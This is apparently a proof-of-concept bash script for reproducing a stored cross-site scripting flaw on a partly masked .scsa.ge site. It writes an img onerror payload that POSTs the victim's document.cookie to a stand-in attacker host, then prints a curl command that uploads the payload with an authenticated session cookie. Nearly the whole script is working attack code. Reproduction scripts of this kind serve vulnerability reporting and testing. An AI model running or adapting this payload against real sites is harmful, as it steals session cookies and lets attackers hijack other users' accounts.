#!/bin/bash
# Generate an XSS payload and outline an upload call for reproduction.
set -euo pipefail

TARGET_URL="https://***************.scsa.ge"
UPLOAD_ENDPOINT="$TARGET_URL/path/to/upload"   # Replace with the real upload endpoint.
SESSION_COOKIE="PHPSESSID=change_me"          # Replace with an authenticated session.
OUT_DIR="artifacts/xss-upload"

mkdir -p "$OUT_DIR"

PAYLOAD_FILE="$OUT_DIR/payload.txt"
cat > "$PAYLOAD_FILE" <<'EOF'
<img src=x onerror="fetch('https://attacker.tld/beacon', {method:'POST', body:document.cookie})">
EOF
echo "Payload written to $PAYLOAD_FILE"

echo "[Optional] Uploading payload with cURL (edit endpoint and cookie before running):"
echo curl -sk -b "'$SESSION_COOKIE'" -F "file=@$PAYLOAD_FILE;type=text/plain" "$UPLOAD_ENDPOINT"

echo "After upload, open the file in a separate user account to confirm stored XSS execution."
